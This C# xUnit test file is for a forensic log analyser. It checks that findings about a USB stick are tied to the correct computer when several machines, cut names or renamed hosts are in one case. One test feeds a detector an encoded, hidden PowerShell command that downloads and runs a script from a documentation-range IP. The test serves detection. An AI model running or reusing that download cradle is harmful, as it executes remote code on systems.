using LogAnalyzer.Dfir.Analysis;
using LogAnalyzer.Dfir.Model;
using LogAnalyzer.Dfir.Profile;
using Xunit;

namespace LogAnalyzer.Dfir.Tests;

/// <summary>Review R19B, 1: with the records of two computers in one case, a stick connected on one of them was named for a program, a command and a session of the other.</summary>
public sealed class TwoStationsMediaTests
{
    private const string A = "LAB-A", B = "LAB-B", Stick = "SanDisk Cruzer", Serial = "SERIE0001";
    private static readonly DateTimeOffset T0 = new(2026, 11, 11, 13, 0, 0, TimeSpan.Zero);
    private static int _row;

    private static TimelineEvent E(string host, string source, string id, double? minute, string user = "", string path = "", string semantics = "", params (string K, string V)[] fields)
    {
        var e = new TimelineEvent
        {
            Time = minute is { } m ? Timestamp.FromUtc(T0.AddMinutes(m).UtcDateTime, "", "test") : Timestamp.Unknown(), TimeSemantics = semantics, Source = source, EventId = id, Host = host, User = user, Path = path,
            EvidenceId = $"EV-{host}-{source.Split(':')[^1].Split('/')[0]}", Locator = $"row={Interlocked.Increment(ref _row)}", Summary = "s",
        };
        foreach (var (k, v) in fields) e.Fields[k] = v;
        return e;
    }

    // a copied registry does not say its computer; the audit of devices does
    private static TimelineEvent Hive(string semantics, double minute) =>
        E("", "USB", "", minute, semantics: semantics, fields: [("Serial", Serial), ("DriveLetter", "E:"), ("FriendlyName", Stick)]);
    private static List<TimelineEvent> Registry() => [Hive("USB device last arrival (DEVPKEY 0066)", 0), Hive("USB device last removal (DEVPKEY 0067)", 60)];
    private static List<TimelineEvent> StickOn(string host) =>
        [.. Registry(), E(host, "EventLog:Security", "6416", 0, fields: [("DeviceId", $@"USBSTOR\DISK&VEN_SANDISK&PROD_CRUZER\{Serial}&0"), ("DeviceDescription", Stick)])];
    /// <summary>A record that only shows that the case has this computer too.</summary>
    private static TimelineEvent From(string host) => E(host, "EventLog:System", "6005", -300);
    private static TimelineEvent Started(string host, double minute, string program) => E(host, "EventLog:Security", "4688", minute, "ana.pop", program, fields: [("NewProcessName", program), ("CommandLine", program)]);
    private static TimelineEvent Typed(string host, double? minute, string command) => E(host, "PowerShellTranscript", "Command", minute, "ana.pop", fields: ("Command", command));
    private static TimelineEvent Logon(string host, double minute, string account) => E(host, "EventLog:Security", "4624", minute, fields: [("TargetUserName", account), ("LogonType", "2"), ("TargetLogonId", "0x3e9")]);

    private static List<Finding> Rules(params TimelineEvent[] events)
    {
        int n = 0;
        return Wp14Rules.Run(events, () => $"F-{++n:D4}", new Wp14Input { Scope = W14.Classified() });
    }

    private static List<Finding> Copies(params TimelineEvent[] events)
    {
        int n = 0;
        return Wp14Rules.CopyOut(events, () => $"F-{++n:D4}", new Wp14Input { Scope = W14.Classified() });
    }

    private static string All(Finding f) => string.Join("\n", [f.Title, f.PlainWhat, f.Description, .. f.Limitations, .. f.RecommendedNextSteps]);

    [Theory]
    [InlineData(A, true)]
    [InlineData(B, false)]
    public void A_program_ran_from_the_stick_only_on_the_computer_where_the_stick_was(string host, bool fromStick)
    {
        var found = Rules([.. StickOn(A), From(A), From(B), Started(host, 5, @"E:\Factura.pdf.exe")]);
        var f = Assert.Single(found, x => x.RuleId == "EXEC-DISGUISED-NAME");
        Assert.Equal(host, f.Host);
        Assert.Contains("a rulat de pe unitatea E:", f.PlainWhat);
        Assert.Equal(fromStick, All(f).Contains(Stick, StringComparison.Ordinal));
        // the letter was of a removable medium on the other computer only
        Assert.Equal(fromStick ? [A] : [], found.Where(x => x.RuleId == "EXEC-FROM-REMOVABLE").Select(x => x.Host));
    }

    [Theory]
    [InlineData(A)]
    [InlineData("")]
    public void With_one_computer_the_stick_is_named_as_before_and_no_computer_is_written(string host)
    {
        var f = Assert.Single(Rules([.. StickOn(A), Started(host, 5, @"E:\Factura.pdf.exe")]), x => x.RuleId == "EXEC-DISGUISED-NAME");
        Assert.Contains($"a rulat de pe unitatea E: (stick-ul „{Stick}”)", f.PlainWhat);
        Assert.Equal("", f.Host);
        var copy = Assert.Single(Copies([.. StickOn(A), Typed(host, 5, @"copy C:\Date\plan.docx E:\")]));
        Assert.Contains(Serial, copy.Description);
        Assert.Equal((Severity.High, ""), (copy.Severity, copy.Host));
    }

    [Fact]
    public void A_copy_command_names_the_stick_of_its_own_computer_only()
    {
        const string command = @"copy C:\Date\plan.docx E:\";
        var both = Copies([.. StickOn(A), From(B), Typed(A, 5, command), Typed(B, 5, command)]);
        var here = Assert.Single(both, f => f.Host == A);
        Assert.Equal(Severity.High, here.Severity);
        Assert.Contains(Serial, here.Description);
        var there = Assert.Single(both, f => f.Host == B);
        Assert.Equal(Severity.Info, there.Severity);
        Assert.DoesNotContain(Serial, All(there));
        Assert.Contains($"probele nu arată ce era unitatea E: pe calculatorul {B}", there.Description);
        Assert.Equal(2, both.Count);
    }

    [Fact]
    public void Where_the_computer_is_not_known_that_is_what_is_said()
    {
        const string command = @"copy C:\Date\plan.docx E:\";
        // the typed history does not say its computer
        var typed = Assert.Single(Copies([.. StickOn(A), From(A), From(B), E("", "PsReadLineHistory", "Command", null, "ana.pop", fields: ("RawLine", command))]));
        Assert.Equal((Severity.Medium, ""), (typed.Severity, typed.Host));
        Assert.Contains("probele nu arată pe care calculator s-a dat comanda", typed.Description);
        Assert.DoesNotContain(Serial, All(typed));
        // nothing ties the copied registry to one of the two
        var registry = Assert.Single(Copies([.. Registry(), From(A), From(B), Typed(A, 5, command)]));
        Assert.Equal((Severity.Medium, A), (registry.Severity, registry.Host));
        Assert.Contains($"dar probele nu arată că acela este {A}", registry.Description);
        Assert.DoesNotContain(Serial, All(registry));
        var run = Assert.Single(Rules([.. Registry(), From(A), From(B), Started(B, 5, @"E:\unealta.exe")]), f => f.RuleId == "EXEC-FROM-REMOVABLE");
        Assert.Contains("probele nu arată că este același calculator", run.PlainWhat);
        Assert.Contains("probele nu arată că este același calculator", run.Description);
    }

    [Fact]
    public void What_followed_a_connection_is_of_the_same_computer()
    {
        TimelineEvent here = Started(A, 12, @"C:\Users\user\Desktop\nota.exe"), there = Started(B, 10, @"C:\Users\user\Desktop\raport.exe");
        var f = Assert.Single(Rules([.. StickOn(A), From(B), here, there]), x => x.RuleId == "MEDIA-AFTER-CONNECT");
        Assert.Equal(A, f.Host);
        Assert.Contains("nota.exe", f.PlainWhat);
        Assert.DoesNotContain("raport.exe", All(f));
        Assert.DoesNotContain(Rules([.. StickOn(A), there]), x => x.RuleId == "MEDIA-AFTER-CONNECT");
        // the page of the medium says the same
        var lines = AfterConnect.DetailLines([.. StickOn(A), From(B), here, there], Serial);
        Assert.StartsWith($"Pe calculatorul {A}. Conectare ", lines[0]);
        Assert.DoesNotContain(lines, l => l.Contains("raport.exe", StringComparison.Ordinal));
        Assert.Equal(["Ce a urmat după conectare: probele nu arată pe care dintre calculatoarele din caz a fost conectat acest suport."], AfterConnect.DetailLines([.. Registry(), here, there], Serial));
        Assert.StartsWith("Conectare ", AfterConnect.DetailLines([.. StickOn(A), here], Serial)[0]);
    }

    [Fact]
    public void A_session_of_another_computer_is_not_a_candidate_for_the_use_of_the_stick()
    {
        var f = Assert.Single(Rules([.. StickOn(A), Logon(A, -30, "ana.pop"), Logon(B, -20, "ion.popescu")]), x => x.RuleId == "MEDIA-USAGE");
        Assert.Equal("ana.pop", f.User);
        Assert.DoesNotContain("ion.popescu", All(f));
        Assert.DoesNotContain(Rules([.. StickOn(A), Logon(B, -20, "ion.popescu")]), x => All(x).Contains("ion.popescu", StringComparison.Ordinal) || x.User.Contains("ion.popescu", StringComparison.Ordinal));
    }

    [Theory]
    [InlineData(A, 1)]
    [InlineData(B, 0)]
    public void The_network_of_another_computer_says_nothing_about_the_stick(string host, int findings)
    {
        int n = 0;
        TimelineEvent[] events = [.. StickOn(A), From(A), From(B), E(host, "EventLog:Microsoft-Windows-NetworkProfile/Operational", "10000", -20, fields: ("Name", "Firma")),
            E(host == A ? B : A, "EventLog:Microsoft-Windows-NetworkProfile/Operational", "10001", -10, fields: ("Name", "Firma")), E(host, "EventLog:Microsoft-Windows-NetworkProfile/Operational", "10001", 30, fields: ("Name", "Firma"))];
        var input = new Wp14Input { Scope = W14.Classified(), Media = W14.Media(W14.Row(Serial, zone: "ROSU")) };
        Assert.Equal(findings, Wp14Rules.Run(events, () => $"F-{++n:D4}", input).Count(f => f.RuleId == "MEDIA-ZONE-ROUNDTRIP"));
    }

    private static TimelineEvent Touched(string host, double minute, string file, string mask) => E(host, "EventLog:Security", "4663", minute, fields:
        [("SubjectUserName", "ana.pop"), ("ObjectType", "File"), ("ObjectName", file), ("AccessMask", mask), ("HandleId", mask), ("ProcessId", "0x2"), ("ProcessName", @"C:\Windows\explorer.exe")]);

    private static List<Finding> Exits(params TimelineEvent[] events)
    {
        int n = 0;
        var profile = new ProcedureProfile { ClassifiedFolders = [new ClassifiedFolderRow { Path = @"D:\Clasificat" }] };
        return [.. Wp14Rules.Run([.. StickOn(A), From(A), From(B), .. events], () => $"F-{++n:D4}", new Wp14Input { Scope = W14.Classified(), Profile = profile }).Where(f => f.RuleId.StartsWith("CLASSIFIED-EXPORT-", StringComparison.Ordinal))];
    }

    [Fact]
    public void A_classified_document_left_on_the_stick_only_from_the_computer_where_the_stick_was()
    {
        const string document = @"D:\Clasificat\plan.docx", read = "0x1", write = "0x2";
        // only read, while a stick was connected: a coincidence in time, on one and the same computer
        var near = Assert.Single(Exits(Touched(A, 2, document, read)));
        Assert.Equal("CLASSIFIED-EXPORT-TO-VERIFY", near.RuleId);
        Assert.Contains(Serial, near.Description);
        Assert.Empty(Exits(Touched(B, 2, document, read)));

        // written on E:, the letter of the stick on LAB-A and of an unknown drive on LAB-B
        var copied = Assert.Single(Exits(Touched(A, 2, document, read), Touched(A, 3, @"E:\plan.docx", write)));
        Assert.Equal("CLASSIFIED-EXPORT-UNJUSTIFIED", copied.RuleId);
        Assert.Contains($"E:\\plan.docx (SN {Serial})", copied.Description);
        var elsewhere = Assert.Single(Exits(Touched(B, 2, document, read), Touched(B, 3, @"E:\plan.docx", write)));
        Assert.Equal("CLASSIFIED-EXPORT-TO-VERIFY", elsewhere.RuleId);
        Assert.DoesNotContain(Serial, All(elsewhere));
        Assert.DoesNotContain("suport amovibil", elsewhere.Description);

        // a removable volume of LAB-B: which stick it was is not known, the one of LAB-A is not named
        var unknown = Assert.Single(Exits(Touched(B, 2, document, read), Touched(B, 3, @"\Device\HarddiskVolume9\plan.docx", write)));
        Assert.Contains("Din probe nu se știe pe care suport.", unknown.Description);
        Assert.DoesNotContain(Serial, All(unknown));
    }

    [Fact]
    public void A_file_trace_that_names_no_computer_is_tied_to_a_stick_by_its_volume_not_by_the_letter()
    {
        TimelineEvent Shortcut() => E("", "LNK", "", 10, path: @"E:\plan.docx", fields: [("LnkFileModifiedUtc", T0.AddMinutes(10).ToString("o")), ("DriveType", "REMOVABLE")]);
        int Files(params TimelineEvent[] events) { var media = Wp14Rules.ObservedUsb(events); return Wp14Rules.ActivityOfMedium(media, Assert.Single(media), events).Count; }
        Assert.Equal(1, Files([.. StickOn(A), Shortcut()]));
        Assert.Equal(0, Files([.. StickOn(A), From(B), Shortcut()]));
    }

    [Fact]
    public void The_same_delete_command_on_two_computers_is_two_findings_each_with_its_computer()
    {
        List<Finding> Deleted(params TimelineEvent[] events) { int n = 0; return DeletionFindings.Run(events, () => $"F-{++n:D4}"); }
        const string command = @"del C:\Users\user\Documents\contract.docx";
        var gone = E("", "USN", "", 6, path: "contract.docx", fields: [("FileName", "contract.docx"), ("Reason", "File delete | Close")]);
        var two = Deleted(Typed(A, 5, command), Typed(B, 5.5, command), gone);
        Assert.Equal([A, B], two.Select(f => f.Host).Order());
        // whose disk the journal is of is not known: its deletion is not told for either of the commands
        Assert.All(two, f => Assert.DoesNotContain("Jurnalul de modificări al discului arată ștergerea", f.Description));
        var one = Assert.Single(Deleted(Typed(A, 5, command), Typed(A, 5.5, command), gone));
        Assert.Equal("", one.Host);
        Assert.Contains("Jurnalul de modificări al discului arată ștergerea", one.Description);
    }

    // ---- one computer under several names (review R20A, 1) ----

    /// <summary>The event logs write a long name whole; what reads the short name of Windows (a PowerShell transcript, the state collected by the application) has it cut at 15 characters.</summary>
    private const string Long = "LABORATOR-CONTABIL", Cut = "LABORATOR-CONTA", Setup = "WIN-ABCDEF12345";

    private static TimelineEvent Numbered(string log, string host, long number, double minute, string id = "6005", params (string K, string V)[] fields)
    {
        var e = new TimelineEvent
        {
            Time = Timestamp.FromUtc(T0.AddMinutes(minute).UtcDateTime, "", "test"), Source = "EventLog:System", EventId = id, Host = host, EvidenceId = log, Locator = $"EventRecordID={number}", Summary = "s",
        };
        foreach (var (k, v) in fields) e.Fields[k] = v;
        return e;
    }

    /// <summary>What the rules say when a stick is connected, a document is copied on it by a typed command and opened from it, and a program is started.</summary>
    private static List<string> Day(string logs, string transcripts, bool with1006, params TimelineEvent[] more)
    {
        TimelineEvent[] partition = with1006 ? [E(logs, "EventLog:Microsoft-Windows-Partition/Diagnostic", "1006", 0, fields:
            [("BusType", "7"), ("Capacity", "8000000000"), ("SerialNumber", Serial), ("Manufacturer", "SanDisk"), ("Model", "Cruzer")])] : [];
        TimelineEvent[] events = [.. Registry(), .. partition, Typed(transcripts, 5, @"copy C:\Date\plan.docx E:\"),
            E("", "LNK", "", 10, path: @"E:\plan.docx", fields: [("LnkFileModifiedUtc", T0.AddMinutes(10).ToString("o")), ("DriveType", "REMOVABLE")]), Started(logs, 12, @"C:\Users\user\Desktop\nota.exe"), .. more];
        return [.. Rules(events).Concat(Copies(events)).Select(f => $"{f.RuleId} {f.Severity}/{f.Confidence} „{f.Host}” {(All(f).Contains(Serial, StringComparison.Ordinal) ? Serial : "fără serie")} {f.PlainWhat}")];
    }

    [Theory]
    [InlineData(Long, Cut, true)]
    [InlineData(Long, Cut, false)]
    [InlineData(Long + ".lab.local", Cut, true)]
    [InlineData(Long + ".lab.local", Cut, false)]
    [InlineData(A + ".lab.local", A, true)]
    [InlineData(A + ".lab.local", A, false)]
    public void A_computer_written_whole_by_one_source_and_cut_by_another_keeps_the_findings_about_its_stick(string whole, string cut, bool with1006)
    {
        var one = Day(whole, whole, with1006);
        Assert.Contains(one, f => f.StartsWith($"MEDIA-COPY-COMMAND High/High „” {Serial} ", StringComparison.Ordinal));
        Assert.Contains(one, f => f.StartsWith("MEDIA-AFTER-CONNECT ", StringComparison.Ordinal));
        Assert.Contains(one, f => f.StartsWith("MEDIA-FILE-ACTIVITY ", StringComparison.Ordinal));
        Assert.Equal(one, Day(whole, cut, with1006));
        Assert.Equal(one, Day(cut, whole, with1006));
    }

    [Theory]
    [InlineData("the event of the change")]
    [InlineData("the numbers of the records")]
    [InlineData("the name of the installation")]      // an old log has only it, and the event of the change is gone
    [InlineData("two names of the installation")]
    public void A_computer_that_was_renamed_keeps_the_findings_about_its_stick(string shownBy)
    {
        TimelineEvent[] old = shownBy switch
        {
            "the event of the change" => [Numbered("EV-SYS", "PC-VECHI", 7, -9000), Numbered("EV-SYS", A, 90, -8000, "6011", ("Data0", "PC-VECHI"), ("Data1", A))],
            "the numbers of the records" => [Numbered("EV-SYS", "PC-VECHI", 7, -9000), Numbered("EV-SYS", A, 8, -8000)],
            "the name of the installation" => [Numbered("EV-SYS", Setup, 7, -9000), Numbered("EV-SYS", A, 90, -8000)],
            _ => [Numbered("EV-SYS", Setup, 7, -9000), Numbered("EV-SYS", "DESKTOP-AB12CD3", 70, -8500)],
        };
        foreach (bool with1006 in new[] { true, false }) Assert.Equal(Day(A, A, with1006), Day(A, A, with1006, old));
    }

    private static string Computers(params TimelineEvent[] events) => string.Join(", ", new RecordStations(events).Names);

    [Fact]
    public void Two_computers_stay_two_whatever_their_names()
    {
        // whole names with the same first 15 characters, in both sources
        Assert.Equal($"{Long}, {Long}-2", Computers(From(Long), From(Long + "-2"), Typed(Long, 5, "dir"), Typed(Long + "-2", 6, "dir")));
        Assert.Equal("PC1.a.local, PC1.b.local", Computers(From("PC1.a.local"), From("PC1.b.local"), Typed("PC1", 5, "dir")));
        // names nobody gave: two of one kind; both used in one time; each with its own log; a third computer that could have had it before
        Assert.Equal("DESKTOP-AB12CD3, DESKTOP-EF45GH6", Computers(Numbered("EV-1", "DESKTOP-AB12CD3", 7, -9000), Started("DESKTOP-EF45GH6", 5, @"C:\x.exe")));
        Assert.Equal($"{A}, {Setup}", Computers(Numbered("EV-1", Setup, 7, 6), Started(A, 5, @"C:\x.exe"), Started(A, 9, @"C:\x.exe")));
        Assert.Equal($"{A}, {Setup}", Computers(Numbered("EV-1", Setup, 7, -9000), Numbered("EV-2", A, 7, 5)));
        Assert.Equal($"{A}, {B}, {Setup}", Computers(Numbered("EV-1", Setup, 7, -9000), Started(A, 5, @"C:\x.exe"), Started(B, 9, @"C:\x.exe")));
        // a name somebody gave, with nothing that says it was changed; one written again after the change
        Assert.Equal($"{A}, PC-VECHI", Computers(Numbered("EV-1", "PC-VECHI", 7, -9000), Numbered("EV-1", A, 90, -8000)));
        Assert.Equal($"{A}, PC-VECHI", Computers(Numbered("EV-1", A, 8, -8000, "6011", ("Data0", "PC-VECHI"), ("Data1", A)), From("PC-VECHI")));
        // each has its own log of the channel, and a third one names both
        Assert.Equal($"{A}, {B}", Computers(Numbered("EV-1", A, 7, -900), Numbered("EV-1", B, 8, -800), Numbered("EV-2", A, 70, -950), Numbered("EV-3", B, 70, -700)));
    }

    [Fact]
    public void A_cut_name_that_fits_two_computers_is_of_neither_and_the_finding_says_why()
    {
        const string other = Long + "-2", command = @"copy C:\Date\plan.docx E:\";
        var f = Assert.Single(Copies([.. StickOn(Long), From(other), Typed(Cut, 5, command)]));
        Assert.Equal((Severity.Medium, ""), (f.Severity, f.Host));
        Assert.Contains($"probele nu arată pe care calculator s-a dat comanda (numele „{Cut}” se potrivește cu mai multe calculatoare din caz)", f.Description);
        Assert.DoesNotContain(Serial, All(f));
        var run = Assert.Single(Rules([.. StickOn(Long), From(other), E(Cut, "BAM", "", 5, path: @"E:\unealta.exe")]), x => x.RuleId == "EXEC-FROM-REMOVABLE");
        Assert.Contains("probele nu arată că este același calculator", run.PlainWhat);
        // an event log does not cut the name: that program ran on a third computer, where E: was not the stick
        Assert.DoesNotContain(Rules([.. StickOn(Long), From(other), Started(Cut, 5, @"E:\unealta.exe")]), x => x.RuleId == "EXEC-FROM-REMOVABLE");
        // a record of the same command with the whole name says on which one it was
        var known = Assert.Single(Copies([.. StickOn(Long), From(other), Typed(Cut, 5, command), Typed(Long, 5, command)]));
        Assert.Equal(Severity.High, known.Severity);
        Assert.Contains(Serial, known.Description);

        // written whole by both sources, each command is of its own computer
        var both = Copies([.. StickOn(Long), From(other), Typed(Long, 5, command), Typed(other, 5, command)]);
        Assert.Equal([(Severity.High, Long, true), (Severity.Info, other, false)], both.Select(x => (x.Severity, x.Host, All(x).Contains(Serial, StringComparison.Ordinal))).OrderByDescending(x => x.Severity));
    }

    // ---- two computers whose names differ only after the 15th character (review R21B, 3) ----

    private const string First = "PC-SECRETARIAT1", Tenth = "PC-SECRETARIAT10";

    [Fact]
    public void Two_computers_whose_event_logs_write_a_short_name_and_a_longer_one_are_two()
    {
        const string both = $"{First}, {Tenth}";
        Assert.Equal(both, Computers(From(First), From(Tenth)));
        // the System log of one and the Security log of the other; a name written with other letters
        Assert.Equal(both, Computers(From(First), Started(Tenth, 5, @"C:\x.exe")));
        Assert.Equal(both, Computers(Started(First, 5, @"C:\x.exe"), From(Tenth), From(First.ToLowerInvariant()), Typed(Tenth, 6, "dir")));
        // what may have the name cut does not make them one, nor a third computer
        Assert.Equal(both, Computers(Typed(First, 4, "dir"), From(First), From(Tenth), Typed(First, 5, "dir")));
        Assert.Equal($"{both}, PC-SECRETARIAT11", Computers(From(First), From(Tenth), From("PC-SECRETARIAT11")));
        // with a domain, for both or for one of them; the short one joined to the domain later
        Assert.Equal($"{First}.lab.local, {Tenth}.lab.local", Computers(From(First + ".lab.local"), From(Tenth + ".lab.local"), Typed(First, 5, "dir")));
        Assert.Equal($"{Tenth}.lab.local, {First}", Computers(From(First), From(Tenth + ".lab.local")));
        Assert.Equal($"{First}.lab.local, {Tenth}.lab.local", Computers(From(First), From(First + ".lab.local"), From(Tenth + ".lab.local")));
        // a third log names first one, then the other: each has its own log of that channel
        Assert.Equal(both, Computers(Numbered("EV-1", First, 7, -900), Numbered("EV-1", Tenth, 8, -800), Numbered("EV-2", First, 70, -950), Numbered("EV-3", Tenth, 70, -700)));
        // the longer name was the short one, which another computer has now: with or without a domain
        TimelineEvent change = Numbered("EV-1", Tenth, 90, -8000, "6011", ("Data0", First), ("Data1", Tenth));
        Assert.Equal(both, Computers(change, From(First)));
        Assert.Equal($"{First}.lab.local, {Tenth}", Computers(change, From(First + ".lab.local")));
    }

    [Theory]
    [InlineData(First, Tenth)]
    [InlineData(Tenth, First)]
    [InlineData(First, Tenth + ".lab.local")]
    public void A_copy_command_on_one_of_two_computers_with_nearly_the_same_name_does_not_name_the_stick_of_the_other(string command, string stick)
    {
        TimelineEvent Asked(string host) => E(host, "EventLog:Microsoft-Windows-PowerShell/Operational", "4104", 5, "ana.pop", fields: ("ScriptBlockText", @"copy C:\Date\plan.docx E:\"));
        TimelineEvent[] logs = [.. StickOn(stick), From(stick), From(command)];
        var f = Assert.Single(Copies([.. logs, Asked(command)]));
        Assert.Equal((Severity.Info, command), (f.Severity, f.Host));
        Assert.DoesNotContain(Serial, All(f));
        Assert.Contains($"probele nu arată ce era unitatea E: pe calculatorul {command} (", f.Description);
        // on its own computer the stick is named, as before
        var own = Assert.Single(Copies([.. logs, Asked(stick)]));
        Assert.Equal((Severity.High, stick), (own.Severity, own.Host));
        Assert.Contains(Serial, own.Description);
    }

    [Fact]
    public void A_transcript_with_the_short_name_is_of_neither_of_the_two_and_the_finding_says_why()
    {
        const string copy = @"copy C:\Date\plan.docx E:\", why = $"(numele „{First}” se potrivește cu mai multe calculatoare din caz)";
        TimelineEvent[] logs = [.. StickOn(Tenth), From(First), From(Tenth)];
        var f = Assert.Single(Copies([.. logs, Typed(First, 5, copy)]));
        Assert.Equal((Severity.Medium, ""), (f.Severity, f.Host));
        Assert.Contains("probele nu arată pe care calculator s-a dat comanda " + why, f.Description);
        Assert.DoesNotContain(Serial, All(f));
        // a drive that no medium of the case had: the computer is not said either
        var unknown = Assert.Single(Copies([.. logs, Typed(First, 5, @"copy C:\Date\plan.docx G:\")]));
        Assert.Contains($"probele nu arată ce era unitatea G: (suport amovibil, alt disc sau folder din rețea) și nici pe care calculator s-a dat comanda {why}", unknown.Description);
        Assert.Equal("", unknown.Host);
        // the longer name is always whole
        var known = Assert.Single(Copies([.. logs, Typed(Tenth, 5, copy)]));
        Assert.Equal((Severity.High, Tenth), (known.Severity, known.Host));
    }

    [Fact]
    public void A_finding_that_took_the_short_name_from_a_transcript_does_not_accuse_the_computer_with_that_name()
    {
        string encoded = "powershell.exe -nop -w hidden -e " + Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')"));
        Finding Suspicious(params TimelineEvent[] more) => Assert.Single(Correlation.Run([.. more, Typed(First, 5, encoded)]), x => x.RuleId == "PS-TRANSCRIPT-SUSPICIOUS");
        var f = Suspicious(From(First), From(Tenth));
        Assert.Equal("", f.Host);
        Assert.Contains($"Stație neprecizată: numele „{First}” din probe se potrivește cu mai multe calculatoare din caz.", f.Limitations);
        // where only one of the two is in the case, as before
        foreach (var one in new[] { First, Tenth }) Assert.Equal(First, Suspicious(From(one)).Host);
        Assert.Equal(First, Suspicious(From(First), From(B)).Host);
    }

    [Theory]
    [InlineData("the event of the change")]
    [InlineData("the numbers of the records")]
    public void One_computer_renamed_from_the_short_name_to_the_longer_one_or_back_stays_one(string shownBy)
    {
        List<(string Before, string After)> changes = [(First, Tenth), (Tenth, First), (First, Tenth + ".lab.local")];
        // with a domain in both names, a cut one written after the change can be of either: only the event tells, as for any other two long names
        if (shownBy == "the event of the change") changes.Add((First + ".lab.local", Tenth + ".lab.local"));
        else Assert.Equal(Tenth + ".lab.local", Computers(Numbered("EV-SYS", First + ".lab.local", 7, -9000), Numbered("EV-SYS", Tenth + ".lab.local", 8, -8000)));
        foreach (var (before, after) in changes)
        {
            TimelineEvent[] old = shownBy == "the event of the change"
                ? [Numbered("EV-SYS", before, 7, -9000), Numbered("EV-SYS", after, 90, -8000, "6011", ("Data0", before.Split('.')[0]), ("Data1", after.Split('.')[0]))]
                : [Numbered("EV-SYS", before, 7, -9000), Numbered("EV-SYS", after, 8, -8000)];
            Assert.Equal(after, Computers(old));
            // its transcripts have the short name, before the change and after it
            foreach (bool with1006 in new[] { true, false })
                Assert.Equal(Day(after, after, with1006), Day(after, First, with1006, [.. old, Typed(First, -8500, "dir")]));
        }
    }

    [Fact]
    public void The_event_of_a_change_that_may_have_the_name_cut_is_of_the_computer_that_wrote_it()
    {
        TimelineEvent Change(string recordOf) => Numbered("EV-1", recordOf, 90, -8000, "6011", ("Data0", "PC-VECHI"), ("Data1", First));
        TimelineEvent old = Numbered("EV-1", "PC-VECHI", 7, -9000);
        string OfOld(string recordOf) => new RecordStations([old, Change(recordOf), From(First), From(Tenth)]).Name("PC-VECHI");
        Assert.Equal(Tenth, OfOld(Tenth));
        Assert.Equal(First, OfOld(First));
        Assert.Equal("PC-VECHI", OfOld("PC-VECHI"));   // not known which of the two: it stays apart
    }

    [Theory]
    [InlineData(Tenth)]
    [InlineData(Tenth + ".lab.local")]
    public void One_computer_of_sixteen_characters_whole_in_its_logs_and_cut_in_a_transcript_stays_one(string whole)
    {
        foreach (bool with1006 in new[] { true, false })
        {
            var one = Day(whole, whole, with1006);
            Assert.Contains(one, f => f.StartsWith($"MEDIA-COPY-COMMAND High/High „” {Serial} ", StringComparison.Ordinal));
            Assert.Equal(one, Day(whole, First, with1006));
        }
    }

    [Fact]
    public void In_a_case_with_two_computers_a_cut_name_gives_the_finding_to_the_whole_one()
    {
        var f = Assert.Single(Copies([.. StickOn(Long), From(B), Typed(Cut, 5, @"copy C:\Date\plan.docx E:\")]));
        Assert.Equal((Severity.High, Long), (f.Severity, f.Host));
        Assert.Contains(Serial, f.Description);
    }
}
